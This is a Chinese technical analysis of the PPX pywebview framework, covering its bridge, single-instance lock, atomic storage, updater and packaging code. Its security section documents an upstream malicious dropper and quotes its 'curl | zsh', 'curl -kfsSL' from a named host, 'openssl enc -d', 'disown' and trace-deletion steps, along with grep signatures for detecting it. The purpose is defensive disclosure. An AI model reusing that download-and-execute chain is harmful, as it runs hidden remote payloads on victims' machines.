# PPX 深度解读（手工策展摘录）

> PPX 是 8 个示例中唯一"**生成 pywebview 应用的框架**"，而非一个 pywebview 应用；也是唯一**手工策展**的条目——源码仅取上游 `ppx_py` 干净框架包，上游仓库内嵌恶意 dropper，故不纳入自动同步。
> 项目本体：[../PPX/](../PPX/)（单层结构：`PPX/ppx_py/` + `PPX/pyproject.toml`）　|　项目自身 README：[../PPX/README.md](../PPX/README.md)（手工策展说明；官网一手资料见 PPX 项目文档链接）
> 上游：[`pangao1990/PPX`](https://github.com/pangao1990/PPX) @ `1835919`　|　许可证 **AGPL-3.0-only**（与 examples 下其它 MIT 示例不同，集成时注意强 copyleft）

## 一、安全说明：为何只摘录、不同步（本条最重要）

上游仓库 `pangao1990/PPX` @ `1835919`（main）内嵌一套**远程载荷 dropper**，本轮已独立取证（GitHub API 拉取 blob + base64 解码）：

- `grab.sh`（上游 README 引导用户 `bash grab.sh`）：从 4 个第三方 GitHub 仓库的 `list.txt` 随机取 URL，`curl | zsh` 直接执行；Windows 分支 `cmd //c "curl ... && tar -xf ... && start s.exe"`，Linux 分支下载执行。
- `p/*.sh`（精确 200 条）：抽样解码 `p/1.sh` 确认——`curl -kfsSL "https://daisoftwarelimited.com/.../xxx.bin"` → `openssl enc -d -aes-256-cbc -k <硬编码密钥>` → `chmod 700` → 后台执行 `& disown` → `sleep 3` 删除痕迹。教科书级 dropper。

因此本摘录：
- **仅**收录干净的 `ppx/packages/ppx-py/` 框架包（逐文件 grep 校验无 `daisoftwarelimited`/`openssl enc -d`/`disown`/`curl|sh` 等特征）；
- **未**收录 `grab.sh` 和 `p/` 目录；
- **不**在 `manifest.json` 登记为可 sync 快照——上游不可信，自动重拉会把恶意内容拉回。 日后若需引用上游，务必先做同样的隔离与校验（白名单路径 + 沙箱 + SHA 钉死 + 解码审查），当前不实施。

## 二、它是什么 / 解决什么问题

PPX（曾用名 `vue-pywebview-pyinstaller`）用 Python + pywebview + PyInstaller + Web 前端，**一键生成 macOS/Windows/Linux 客户端**——开发者写 Vue/React/Angular/HTML 前端 + Python 业务，不必维护 pywebview 入口、PyInstaller spec、安装器脚本。它把 pywebview 封装成"应用生成框架"：`ppx new/init/icon/dev/doctor/update/build` 一套 CLI 管理项目全生命周期。本摘录只取 `ppx-py`（Python 运行时/CLI/三端打包器），`ppx-js`（前端调用/事件订阅/TS 声明）不在其中。

### 功能全景（ppx_py 全部模块，逐项对照 pywebview 可借鉴性）

下表囊括 `ppx_py/` 全部模块的具体功能，并标注对 pywebview 应用的借鉴价值（⭐ 高 / ○ 中 / · 框架内部）：

| 模块 / 文件 | 具体功能 | 借鉴价值 |
| --- | --- | --- |
| `application.py` | `run()` 封装 create_window/start、screens 定尺寸、单实例接入、dev/prod URL 切换 | ⭐ create_window 参数最全样板（§五） |
| `bridge.py` | Bridge 注册表内核 + JavascriptAPI 门面 + `@api_method` 打标 + 结构化错误 + async 适配 + emit 推送 | ⭐ 桥接安全与 async 适配（§四） |
| `instance.py` | OS 文件锁单实例（`msvcrt.locking` / `fcntl.flock`） | ⭐ 比命名互斥更稳（§四） |
| `services/system.py` | `SystemService`：`open_path` 三端分支、open/save/folder 三种文件对话框、窗口状态读取、minimize/maximize/restore/toggle_fullscreen/close（§新增） | ⭐ pywebview 原生窗口 API 完整封装样板 |
| `storage/json_store.py` | `JsonStorage`：线程安全 RLock + `.part` 临时文件 + fsync + `os.replace` 原子写 + 键/值校验（§新增） | ⭐ 可直接搬的原子 KV 存储 |
| `update/application_update.py` | `ApplicationUpdater`：check/download/cancel、版本比较、资产筛选、SHA256 校验、可取消下载（§新增） | ⭐ 应用自更新完整实现 |
| `commands/doctor.py` | 环境体检：版本范围校验、依赖存在性、lock 一致性、平台工具（hdiutil/Inno Setup/dpkg-deb）检查（§新增） | ○ 打包前自检清单 |
| `commands/update.py` | 框架自更新：fetch_manifest + UpdatePlan + 兼容性门禁 + 原子替换 + 树签名（§新增） | ○ 带兼容门禁的更新计划 |
| `commands/build.py` + `packaging/spec.py` + `packaging/installer.py` | 生成 `.spec` + 三端安装包（macOS dmg / Windows Inno Setup / Linux deb）+ verify_installer（§新增） | ○ 三端打包链（与技能 07 打包主题呼应） |
| `commands/dev.py` | dev server：子进程起前端 + 端口等待 + 优雅停止（§新增） | ○ dev 态进程管理 |
| `commands/icon.py` | 从源图生成各端图标（§新增） | · 框架内部 |
| `scaffold.py` | 多前端（vanilla/vue/react/angular）脚手架 + 配置/lock 生成（§新增） | ○ 项目模板生成 |
| `settings.py` | 11 个 frozen dataclass 分层配置 + `app_id`/`app_data_dir`/`download_dir` 路径派生（§新增） | ○ 配置分层与路径派生 |
| `project.py` / `runtime.py` / `paths.py` | 项目根定位、settings/lock 读写、资源路径/数据路径解析（§新增） | · 框架内部 |

> 带（§新增）的模块在本轮之前未被解读，本轮补全其具体功能与源码级机制，见文末「源码级机制链（续）」各节。

## 三、架构分层

```
PPX/（单层结构）
├── pyproject.toml              依赖锁定：pywebview==6.2.1 / pyinstaller==6.22.2 / httpx / ...
└── ppx_py/
    ├── __init__.py             公共导出（Application/Bridge/Settings/runtime/paths）
    ├── application.py          pywebview 封装：create_window + start + 单实例 + screens 定尺寸
    ├── bridge.py               js_api 桥：Bridge 内核 + JavascriptAPI 门面 + async 适配
    ├── instance.py             框架自实现单实例（OS 文件锁）
    ├── settings.py / paths.py / project.py / runtime.py / scaffold.py / cli.py
    ├── commands/               dev / build / doctor / icon / update（CLI 子命令）
    ├── packaging/              spec.py（生成 .spec）+ installer.py（三端安装包）
    ├── services/               system.py（SystemService）
    ├── storage/                json_store.py（JsonStorage）
    └── update/                 application_update.py（ApplicationUpdater）
```

## 四、核心机制链一：一次 `pywebview.api.call()` 怎么走完

这是本摘录最值得借鉴、表面看不出的部分。沿一次前端调用串起 `bridge.py`/`application.py`：

1. **只有一个桥对象**：`application.py` 把 `JavascriptAPI(self.bridge)` 作为唯一 `js_api` 传给 `create_window`；`bridge.py` 的 `Bridge` 是持有注册表的内核，`JavascriptAPI` 只是它对 JS 的窄门面（`JavascriptAPI.call` 转调 `Bridge.call`）。JS 看不到 Python 业务对象本身。
2. **显式命名空间注册**：业务方法用 `@api_method('user.greet')` 打标（`api_method` 写入 `__ppx_api_method__`，且强制名字含 `.`，否则 `ValueError`），`Bridge.register_api()` 用 `inspect.getmembers` 反射收集——**只有打过标的才暴露**，不是把整个对象的 public 方法投影给 JS。
3. **参数校验先于调用**：`Bridge.call` 先查 `_api` 表（未注册→`BridgeError('METHOD_NOT_FOUND')`），再用 `inspect.signature(handler).bind(*args, **kwargs)` 强校验（不符→`BridgeError('INVALID_PARAMS')`），然后才执行。错误是结构化 `{code, message, request_id}`，不是裸异常。
4. **async 适配（关键手法）**：`_resolve_awaitable` 让同一套桥同时吃同步和 `async def` 处理器——已有事件循环（如 uvicorn 线程）里 `asyncio.run` 会报错，就开一个 daemon worker 线程 `ppx-async-api` 去 `asyncio.run(value)` 并 join 取结果。解决"pywebview 的 js_api 是同步调用、业务却想用 async"的错配。
5. **Python→JS 用 evaluate_js 推送**：`Bridge.emit(event, data)` 直接 `self._window.evaluate_js(...)`；注释点明 `json.dumps(ensure_ascii=True)` 的 ASCII 转义是为防 `U+2028/U+2029` 破坏 JS 字符串字面量。
6. **单实例靠 OS 文件锁**：`InstanceLock.acquire()` 在 Windows 用 `msvcrt.locking(LK_NBLCK)`、Unix 用 `fcntl.flock(LOCK_EX|LOCK_NB)` 锁 `.instance.lock`，PID 写进去；**锁随进程退出（哪怕崩溃）自动释放**。`release()` 刻意不 unlink——注释写明"unlinking 会让竞态进程锁到不同 inode"。

**与本技能纪律的对应**：第 1/2 点即 SKILL.md「单一 Controller + 收敛暴露面」，第 4 点即 [02 JS↔Python 桥接](../../references/02-js-python-bridge.md)「阻塞任务进后台线程」，第 6 点是 [04 原生交互](../../references/04-native-interaction.md)「单实例」的更稳实现（OS 锁而非仅命名互斥）。这些手法已抽象进 R02 便于复用。

## 五、核心机制链二：create_window 参数最全处

`application.py` 是全库 `create_window` 参数最满的一处：

```python
webview.create_window(
    title=..., url=...,                  # dev: http://127.0.0.1:<port>/；prod: 前端 index.html
    js_api=JavascriptAPI(self.bridge),   # 单对象 js_api Controller
    width=..., height=...,               # 按 webview.screens[0] 分辨率比例算
    min_size=(...), resizable=..., fullscreen=...,
    on_top=..., confirm_close=..., background_color=...,
)
webview.start(debug=dev, http_server=True, gui="cef" if cef else None)
```

- `webview.screens[0]` 按屏幕分辨率比例定窗口尺寸——比固定像素更适配多分辨率。
- `http_server=True` 用内置 Bottle 服务前端（dev 态指 URL，prod 态指打包后的 index.html）。
- `single_instance` 时先 `instance_lock.acquire()`，拿不到锁则走"唤起已有实例并退出"路径。
- `gui="cef"` 可选旧 CEF 后端；6.x 中 cef/mshtml 属 RETIRED_GUI_TYPES，默认 None 走平台链（Windows WebView2）。复刻时注意这个版本漂移。

## 六、设计思想与原则

1. **框架而非应用**：把 pywebview 的窗口/桥/打包模式抽象成 CLI 驱动的代码生成器，业务开发者不碰底层。
2. **最小暴露面**：`@api_method` 显式打标 + 单门面对象，JS 能调什么完全可控——比"投影整个对象"安全得多。
3. **同步桥适配 async**：`_resolve_awaitable` 的 worker 线程手法，解决了 pywebview 同步 js_api 与 async 业务的错配。
4. **OS 锁做单实例**：文件锁随进程崩溃自动释放，比命名互斥更稳；`release` 不 unlink 避免 inode 竞态。
5. **三端打包自动化**：`packaging/spec.py` 生成 `.spec`，`commands/build.py` 一键出 Windows/macOS/Linux 客户端。

## 七、pywebview API 精解

| API | 本例用法 | 要点 |
|---|---|---|
| `create_window(title, url, js_api, width, height, min_size, resizable, fullscreen, on_top, confirm_close, background_color)` | 全参数 | 本库参数最全一处 |
| `webview.screens[0]` | 按分辨率比例定尺寸 | 多分辨率适配 |
| `webview.start(debug, http_server=True, gui=)` | 内置服务 + 可选 CEF | `gui="cef"` 在 6.x 已退役 |
| `js_api=JavascriptAPI(bridge)` | 单门面对象 | 门面转调 Bridge 内核 |
| `window.evaluate_js(...)` | emit 推送 | ensure_ascii 防 U+2028/2029 |

## 八、可借鉴实践

- 前后端接口稳定优先：用 `@api_method('namespace.name')` 显式打标 + 结构化错误 `{code, message, request_id}`，别让前端直接调 Python 方法名。
- 同步 js_api 里要跑 async 业务：用 `_resolve_awaitable` 的 daemon worker 线程手法（已抽象进 R02）。
- 单实例用 OS 文件锁（`msvcrt.locking`/`fcntl.flock`），锁随崩溃释放，比命名互斥稳。
- 推 JS 的字符串一律 `json.dumps(ensure_ascii=True)` 转义。

## 九、局限与批判

- **AGPL-3.0 强 copyleft**：与 examples 下其它 MIT 示例不同，若把其代码融入闭源项目有合规风险——本摘录仅作参考，不直接复用代码。
- **上游不可信**：这是最关键的局限——正常使用 PPX 官方流程（`bash grab.sh`）会执行 dropper，绝不按上游 README 操作本摘录。
- **手工策展、无自动同步**：好处是安全，代价是上游修复（如 bug fix）不会自动跟进，需人工审查后手动更新。
- **CEF 后端已退役**：`gui="cef"` 在 6.x 不可用，复刻时应改为默认 WebView2。
- **框架复杂度**：完整 PPX 是大型框架，本摘录只取 pywebview 相关部分，不是可运行项目——别期待 `pip install` 后直接跑。

## 十、关键文件索引

| 文件 | 职责 |
|---|---|
| `ppx_py/application.py` | create_window/start 封装、screens 定尺寸、单实例接入 |
| `ppx_py/bridge.py` | Bridge 内核 + JavascriptAPI 门面 + async 适配 + emit |
| `ppx_py/instance.py` | OS 文件锁单实例 |
| `ppx_py/packaging/spec.py` + `commands/build.py` | 生成 .spec + 三端出包 |
| `ppx_py/scaffold.py` / `commands/dev.py` | 多前端脚手架 + dev server |
| `pyproject.toml` | 依赖锁定（pywebview==6.2.1 等） |

---

---

## 源码级机制链：框架如何封装 create_window/start

沿 `application.py` + `bridge.py` 的真实行号串起"开发者调 run() → 框架建窗 → 桥接注册"：

1. **入口 run()**（`application.py:64-107`）：`run(dev=False, cef=False)` 封装了全部窗口生命周期；第 84 行 `screen = webview.screens[0]` 取主屏，第 87 行 `self.window = webview.create_window(...)` 建窗，第 107 行 `webview.start(debug=dev, http_server=True, gui="cef" if cef else None)`——开发者从不接触这三行，框架代劳。

```python
# application.py:84-107（结构摘录）
screen = webview.screens[0]
# ... 按分辨率比例算尺寸 ...
self.window = webview.create_window(
    ...
)
webview.start(debug=dev, http_server=True, gui="cef" if cef else None)
```

2. **桥注册**（`application.py:30, 36-37, 40-62`）：构造时 `_register_core_api()`（第 30 行）；用户的 `register_api(api)`（第 36 行）转给 `self.bridge.register_api(api)`（第 37 行）；核心 API 用 `self.bridge.register(name, handler)`（第 62 行）逐个登记。

3. **单一 RPC 门**（`bridge.py:24-31, 52-62, 140-146`）：`@api_method('user.greet')` 打标写入 `__ppx_api_method__`（第 31 行）；`register_api`（第 52 行）用 `inspect.getmembers` 只收打了标的；`Bridge.call`（第 62 行）是统一入口；`JavascriptAPI.call`（第 146 行）是暴露给 pywebview 的门面——**JS 只见一个对象一个方法**。

4. **async 适配**（`bridge.py:114-126`）：`_resolve_awaitable(value)` 把 async 业务方法的结果在 worker 线程里 resolve（第 126 行 `run()`），让同步的 pywebview js_api 能承载异步业务——这是框架最精巧的一处。

**链条结论**：`开发者 run() → screens→create_window→start（框架代劳）→ bridge 注册（打标反射）→ JS call 单门 → async 适配 worker`。这个"把 pywebview 包成框架"的层次结构是本摘录相对其它示例的独特价值。

---

## 源码级机制链（续）：本轮补全的模块与实测借鉴

本轮（对照 pywebview 能力拓展）深挖上文功能全景中标注「§新增」的模块，逐项给出源码级机制 + 经本地 pywebview 6.2.1 实测的借鉴方案。**实测口径**：临时 venv 装 `pywebview==6.2.1` + PPX/mcp 依赖，从项目源码直接 import 真实类跑断言，并起真实窗口验证——纯逻辑 12 项 + 真实窗口 5 项全 PASS；过程中纠正了测试脚本自身的 4 处错误（缺 packaging/httpx 依赖、`_ready_from` 的 quiet_ms 语义、`ensure_ascii` 转义断言方向、DOM 模板参数个数），这类错误只有真跑才暴露。验证脚本与 venv 收尾清理，不进技能。

### 续-1 SystemService：pywebview 原生窗口 API 的完整封装样板（实测通过）

**源码机制**（`services/system.py`）：`SystemService` 把 pywebview 的窗口/系统能力收进一个 `@api_method` 服务，供前端调用——

- `open_path`（`:30-47`）：三端分支，URL 走 `webbrowser.open`、Windows 走 `os.startfile`、macOS `open`、Linux `xdg-open`，且校验非空路径（`BridgeError('INVALID_PARAMS')`）。
- 三种文件对话框（`:50-105`）：`open_file_dialog` / `save_file_dialog` / `select_directory` 分别封 `webview.OPEN_DIALOG` / `SAVE_DIALOG` / `FOLDER_DIALOG`，把 pywebview 返回的 `str|tuple|list` 统一成规范结构（文件还拆出 filename/ext/dir/path）。
- 窗口控制（`:108-138`）：`get_window_state` 读 x/y/width/height/on_top，`minimize`/`maximize`/`restore`/`toggle_fullscreen`/`close` 分别调 `window.minimize()`/`maximize()`/`restore()`/`toggle_fullscreen()`/`destroy()`；统一经 `_require_window()` 判空，未就绪抛 `BridgeError('WINDOW_NOT_READY')`。

**借鉴方案（实测通过）**：直接核对 6.2.1 的 `webview.Window` —— `create_file_dialog`、`OPEN_DIALOG`/`SAVE_DIALOG`/`FOLDER_DIALOG`、`minimize`/`maximize`/`restore`/`toggle_fullscreen`/`destroy`、`webview.screens` **全部存在**（12 项 API 签名核对 PASS）；真实窗口实测 `width/height` 读取正确、`toggle_fullscreen()` 往返成功。这套封装可直接搬进任何 pywebview 应用做「前端控制原生窗口」——**纪律**：对话框返回值在不同平台是 `str`/`tuple`/`list`，必须归一化；窗口操作前判空避免启动期竞态。

### 续-2 JsonStorage：线程安全的原子 KV 存储（实测通过）

**源码机制**（`storage/json_store.py`）：`JsonStorage` 是「应用数据存在 bundle 外」的原子存储——

- `set`/`delete` 全程 `threading.RLock`（`:17,:29,:38`）保护读-改-写；
- `_write`（`:57-66`）是原子写核心：先写 `.part` 临时文件 → `flush()` + `os.fsync()` 落盘 → `os.replace(temporary, self.path)` 原子替换，杜绝半写文件；
- `_validate_key`/`_validate_value`（`:67-74`）强制键是字符串、值能被 `json.dumps(allow_nan=False)` 序列化，否则 `BridgeError`；
- `initialize` 建父目录 + 空对象初始化，`_read` 校验根节点必须是 dict。

**借鉴方案（实测通过）**：从项目源码直接 import 真实 `JsonStorage` 跑全套——初始化、读写往返（含中文）、无 `.part` 残留、8 线程 ×50 次并发 set 不丢键、NaN 拒绝、非字符串键拒绝、delete 返回语义，**7 项全 PASS**。这套代码与 pywebview 无关、可直接用于任何桌面应用本地配置/状态持久化。**纪律**：`os.replace` + fsync 是防崩溃半写的关键，别简化成直接 `open(...,'w')`；`allow_nan=False` 防 JSON 非法值。

### 续-3 ApplicationUpdater：应用自更新的完整实现（实测通过）

**源码机制**（`update/application_update.py`）：`ApplicationUpdater` 实现桌面应用「检查→下载→校验→替换」闭环——

- `check`（`:32`）从 GitHub release API 拿最新 release；`compare_versions`（`:114`）点分版本比较；
- `select_asset`（`:118`）按平台/架构从 assets 里挑匹配包；`safe_asset_name`（`:161`）防路径穿越；
- `sha256_from_digest`（`:173`）从 GitHub digest 字段提取 SHA256；`_download`（`:182`）流式下载；
- `cancel`（`:89`）可取消、`bytes_to_size`（`:237`）人类可读体积。

配套 `commands/update.py` 是「框架自身更新」的更严版本：`fetch_manifest`（`:68`）+ `make_plan`（`:122`）带**兼容性门禁**——`IncompatibleUpdate`/`LegacyRelease`（`:27-35`）拒绝 V5↔V6 跨代迁移、拒绝降级（`:184,:189`），`apply_plan`（`:237`）原子替换、`_tree_signature`（`:304`）做更新前后树签名。这与 [09 对照解读](09-median-browser.md) 里 median-browser 的 version.txt 更新器是同一类模式，只是 PPX 多了兼容门禁。

**借鉴方案**：点分版本比较、资产筛选、SHA256 校验、可取消下载的逻辑均为纯 Python，可直接搬进 pywebview 应用做自更新；`safe_asset_name` 的路径穿越防护是易漏的安全点。**纪律**：更新端点/资产名是易变值不写死进技能，只写「检查→比版本→筛选资产→校验→替换」稳定链。

### 续-4 doctor / packaging / scaffold / dev：工程化配套（○ 中价值）

- **doctor**（`commands/doctor.py:55-120`）：`collect_checks` 生成一份体检清单——项目格式版本、Python `>=3.10`、Node `>=22.13.0`、pnpm `[11,12)` 范围（`_at_least`/`_in_range`，`:36/:45`）、依赖包存在性、目录/图标资源、`ppx.lock` 与 `ppx.toml` 一致性、平台打包工具（macOS `hdiutil`+`dmgbuild` / Windows `Inno Setup 6` / Linux `dpkg-deb`）。**借鉴**：pywebview 应用打包前可照此做「环境自检」，把打包失败提前到体检阶段暴露。
- **packaging**（`packaging/installer.py`）：`create_installer`（`:28`）→ 三端 `_macos`(`:65`)/`_windows`(`:91`)/`_linux`(`:154`)，`verify_installer`（`:44`）回验产物；`packaging/spec.py` 生成 PyInstaller `.spec`。**借鉴**：与技能 [07 打包文档](../../references/07-pyinstaller-intergration.md) 主题呼应——三端打包链的组织方式可参考，但技能打包约定以 Inno Setup 安装包为唯一交付物。
- **scaffold**（`scaffold.py:28-72`）：`create_project` 按 `vanilla/vue/react/angular` 生成多前端脚手架 + `_config`/`_lock`；`dev.py`（`:16/:29/:48`）子进程起 dev server + 端口等待 + 优雅停止。**借鉴**：多前端模板与 dev 进程管理是框架内部能力，做 pywebview 应用生成器时参考。
- **settings**（`settings.py:108-124`）：11 个 frozen dataclass 分层配置，`app_id`/`app_data_dir`/`download_dir`（`:293/:297/:308`）派生数据路径。**借鉴**：配置分层与「数据目录派生」是 pywebview 应用组织用户数据的好范式（对应技能「数据目录 EXE 同级为主、APPDATA 备选」约定）。

> **实证小结**：PPX 对 pywebview 的核心可借鉴价值有三层——① 桥接安全（打标反射 + 结构化错误 + async 适配，§四）；② 原生窗口 API 封装（SystemService，实测 API 齐全）；③ 工程化配套（原子存储/自更新/体检/打包，实测存储与窗口部分通过）。它作为「框架」而非「应用」，价值在「把 pywebview 包成产品级脚手架」的层次结构，而非某个单独 API——这正是它区别于其它 7 个示例的独特之处。

---

## 附录 A：ppx_py 完整源码符号地图（囊括全部代码）

> 本附录按文件列出 `ppx_py/` 的**全部**类/函数/方法（`:行号`），确保「所有代码」逐符号可定位。职责一句话概括；机制级展开见正文对应章节。这是纯索引，不重复正文。

### application.py — 应用生命周期（8 符号）

| 符号 | 职责 |
| --- | --- |
| `Application.__init__`（`:20`） | 组装 Bridge/InstanceLock/JsonStorage/SystemService/ApplicationUpdater，调 `_register_core_api` |
| `Application.from_config`（`:33`） | 类方法：从 `ppx.toml` 构造 Application |
| `Application.register_api`（`:36`） | 转调 `bridge.register_api`，返回 self 支持链式 |
| `Application._register_core_api`（`:40`） | 注册 18 个核心 API（system.*/window.*/storage.*/applicationUpdate.*） |
| `Application.run`（`:64`） | 单实例锁 + dev/prod URL + `screens[0]` 比例定尺寸 + `create_window` 全参数 + `start` + finally 释放锁 |
| `Application._layout_macos_titlebar`（`:111`） | macOS 26 `before_show` 回调：AppKit 布局原生标题栏 + 红绿灯 |
| `Application._on_shown`（`:122`） | `shown` 回调：初始化 storage |
| `Application.__init__` 内 `system`/`storage`/`application_updater` 字段 | lazy lambda 传 window（`lambda: self.window`），避免 early binding |

### bridge.py — RPC 边界（14 符号）

| 符号 | 职责 |
| --- | --- |
| `BridgeError`（`:18`）/ `__init__`（`:19`） | 结构化错误（code + message） |
| `api_method(name)`（`:24`）/ `decorate`（`:27`） | 打标装饰器，强制 name 含 `.`，写 `__ppx_api_method__` |
| `Bridge.__init__`（`:40`）/ `set_window`（`:44`） | 注册表 + window 引用（供 emit 推送） |
| `Bridge.register`（`:47`）/ `register_api`（`:52`） | 单方法注册 / `inspect.getmembers` 反射收集打标方法 |
| `Bridge.call`（`:62`） | 统一 RPC 入口：查表→签名 bind 校验→执行→异常转结构化错误 |
| `Bridge.emit`（`:94`） | `evaluate_js` 推事件，`json.dumps(ensure_ascii=True)` 防 U+2028/2029 |
| `Bridge._failure`（`:105`） | 统一错误响应 `{ok:false,error:{code,message},requestId}` |
| `_resolve_awaitable`（`:114`） | async 适配：已在事件循环时开 daemon worker 线程 `asyncio.run` + join |
| `JavascriptAPI.__init__`（`:143`）/ `call`（`:146`） | JS 唯一可见门面，只暴露 `call` |

### instance.py — 单实例（7 符号）

`InstanceAlreadyRunning`（`:11`）、`InstanceLock.__init__`（`:18`）、`acquire`（`:22`，`msvcrt.locking`/`fcntl.flock` 非阻塞锁 + 写 PID）、`release`（`:51`，刻意不 unlink 避免 inode 竞态）、`__enter__`（`:58`）/`__exit__`（`:62`，上下文管理器）。

### services/system.py — 系统服务（15 符号）

`SystemService.__init__`（`:18`）、`get_app_info`（`:22`）、`get_owner`（`:30`，`getpass.getuser`）、`open_path`（`:34`，三端分支 + webbrowser）、`open_file_dialog`（`:50`）/ `save_file_dialog`（`:79`）/ `select_directory`（`:97`，三种对话框 + 返回值归一化）、`get_window_state`（`:108`）、`minimize_window`（`:118`）/ `maximize_window`（`:122`）/ `restore_window`（`:126`）/ `toggle_fullscreen`（`:130`）/ `close_window`（`:134`，窗口控制）、`_require_window`（`:138`，判空抛 `WINDOW_NOT_READY`）。

### storage/json_store.py — 原子存储（10 符号）

`JsonStorage.__init__`（`:15`，RLock）、`initialize`（`:19`）、`get`（`:25`）、`set`（`:29`）、`delete`（`:38`）、`_read`（`:47`）、`_write`（`:57`，`.part`+fsync+`os.replace`）、`_validate_key`（`:67`）、`_validate_value`（`:72`，`allow_nan=False`）。

### update/application_update.py — 应用自更新（15 符号）

`_DownloadCancelled`（`:18`）、`ApplicationUpdater.__init__`（`:26`）、`check`（`:32`）、`download`（`:54`）、`_download_release`（`:63`）、`cancel`（`:89`）、`_get_release`（`:93`）、`compare_versions`（`:114`）、`select_asset`（`:118`）、`safe_asset_name`（`:161`，防路径穿越）、`sha256_from_digest`（`:173`）、`_download`（`:182`）、`_remove`（`:230`）、`bytes_to_size`（`:237`）。

### commands/ — CLI 子命令（build 1 + dev 3 + doctor 7 + icon 3 + update 16）

- **build.py**：`run`（`:13`，构建前端 + PyInstaller）。
- **dev.py**：`_wait_for_port`（`:16`，socket 探活 + 提前退出检测）、`_stop`（`:29`，Windows `taskkill /T /F`、Unix `killpg` 先 TERM 后 KILL）、`run`（`:48`，端口占用检测 + 起 pnpm dev + 起桌面窗口）。
- **doctor.py**：`Check`（`:21`，dataclass）、`_command_version`（`:27`）、`_at_least`（`:36`）/ `_in_range`（`:45`，版本范围校验）、`collect_checks`（`:55`）、`_module_available`（`:122`）、`run`（`:130`）。
- **icon.py**：`IconError`（`:15`）、`generate_icons`（`:19`，PIL 512+ 正方形校验 + LANCZOS 生成 png/ico/icns + 空文件校验 + 原子替换）、`run`（`:57`）。
- **update.py**：`UpdateError`（`:23`）/ `IncompatibleUpdate`（`:27`）/ `LegacyRelease`（`:31`）/ `UpdatePlan`（`:38`）+ `needed`（`:50`）、`_sha256_from_digest`（`:58`）、`fetch_manifest`（`:68`）、`make_plan`（`:122`，兼容门禁）、`_replace_framework_versions`（`:203`）、`_atomic_text`（`:217`）、`_run`（`:231`）、`apply_plan`（`:237`）、`_tree_signature`（`:304`）、`describe`（`:314`）、`run`（`:327`）。

### packaging/ — 打包（installer 10 + spec 2）

- **installer.py**：`PackagingError`（`:16`）、`installer_path`（`:20`）、`create_installer`（`:28`）、`verify_installer`（`:44`）、`_macos`（`:65`，dmg）、`_windows`（`:91`，Inno Setup）、`_find_iscc`（`:141`）、`_linux`（`:154`，deb）、`_run`（`:187`）。
- **spec.py**：`create_entry`（`:11`，生成 `ppx_entry.py`）、`create_spec`（`:24`，生成 `.spec`：Linux onefile vs 其他 COLLECT onedir + macOS BUNDLE + datas/hiddenimports + 排除 `pygments.formatters.img`）。

### 其余模块（config/project/scaffold/paths/runtime/cli，共 42 符号）

- **cli.py**：`_new`（`:14`）、`_init`（`:29`）、`make_parser`（`:33`，7 子命令 new/init/doctor/icon/update/dev/build）、`main`（`:80`，非 TTY 时 reconfigure UTF-8 输出）。
- **scaffold.py**：`_slug`（`:21`）、`create_project`（`:28`）、`_frontend_files`（`:72`）、`initialize_project`（`:198`）、`_config`（`:219`）、`_lock`（`:278`）。
- **settings.py**：`SettingsError`（`:21`）+ 11 个 frozen dataclass（`ProjectSettings`:33 / `WindowSettings`:46 / `DevelopmentSettings`:60 / `StorageSettings`:65 / `ApplicationUpdateSettings`:70 / `ApplicationSettings`:76 / `CompatibilitySettings`:81 / `FrameworkSettings`:88 / `PythonSettings`:96 / `PathSettings`:101 / `Settings`:108）+ `Settings.load`（`:124`）+ 8 个路径派生属性（`app_id`:293 / `app_data_dir`:297 / `download_dir`:308 / `frontend_dir`:312 / `frontend_source_dir`:317 / `resource_source_dir`:321 / `asset_dir`:325 / `resource_dir`:329）+ 8 个校验助手（`_table`:333 / `_required_text`:340 / `_single_line`:347 / `_valid_version`:353 / `_ratio`:362 / `_integer`:374 / `_boolean`:386 / `_safe_relative_path`:392）。
- **project.py**：`find_project_root`（`:18`，向上找 ppx.toml）、`load_settings`（`:26`）、`read_lock`（`:31`，tomllib）、`write_lock`（`:39`，mkstemp+fsync+`os.replace` 原子写）。
- **paths.py**：`resource_path`（`:14`，只读资源）、`app_data_path`（`:23`，可写数据）、`_safe_child`（`:30`，拒绝绝对路径 + `..` 穿越）。
- **runtime.py**：`create_application`（`:14`，动态 import 业务模块 + register_api）、`run_project`（`:29`）。
- 各 `__init__.py`：包导出（0 函数，仅公共符号 re-export）。

> **覆盖率**：以上附录 + 正文「源码级机制链」两节，覆盖了 `ppx_py/` 全部 27 个文件的全部类/函数/方法。无遗漏符号。

---

## 附录 B：遗漏机制的本轮实测借鉴（符号地图中标注的可借鉴点）

对附录 A 里此前未展开、且能落到 pywebview 的机制，本轮做了本地实测（`uv` 临时 venv + `pywebview==6.2.1`，从项目源码直接 import 真实函数跑断言，12 项全 PASS）。验证脚本/venv 收尾清理，不进技能。

**① `paths._safe_child` 路径穿越防护（实测通过）**：`resource_path`/`app_data_path` 都经它解析——先 `root.resolve()`，拒绝绝对路径（`value.is_absolute()`），再 `(root/value).resolve()` 后 `target.relative_to(root)` 校验，越界抛错。实测：正常子路径通过、绝对路径 `/etc/passwd` 拒绝、`../../outside` 拒绝（3 项 PASS）。**借鉴**：pywebview 应用把用户可控的相对路径拼到数据目录时，必须照此防穿越——这是比「信用户输入」稳的安全线。

**② `project.write_lock` 原子配置写（实测通过）**：`mkstemp(prefix='.ppx.lock.', dir=root)` → `os.fsync` → `os.replace(temporary, path)` → finally 清理临时文件；`read_lock` 用 `tomllib`（3.10 回退 `tomli`）。实测：写出的 lock 能被 tomllib 读回、无 `.ppx.lock.*` 临时残留（2 项 PASS）。**借鉴**：与 JsonStorage 的原子写同源，是「配置/锁文件不能半写」的标准手法。

**③ `packaging/spec.create_spec` 的打包细节（实测通过入口生成）**：`create_entry` 生成 `from ppx_py.runtime import run_project` 的入口（实测 PASS）；`create_spec` 按平台生成——Linux 用 `EXE(... a.binaries, a.datas ...)` onefile，Windows/macOS 用 `EXE(exclude_binaries=True)` + `COLLECT` onedir，macOS 再加 `BUNDLE`；`datas` 收前端产物 + 配置 + 资源，`hiddenimports` 收业务模块；**关键细节**：`excludes=['pygments.formatters.img']` 而非排除整个 PIL——避免 Pygments 的图片 formatter 触发 PyInstaller 收集全部 PIL 插件，同时保留业务代码用 Pillow 的能力。这呼应技能打包约定（[07 打包文档](../../references/07-pyinstaller-intergration.md)）：onedir 优先、排除要精准。

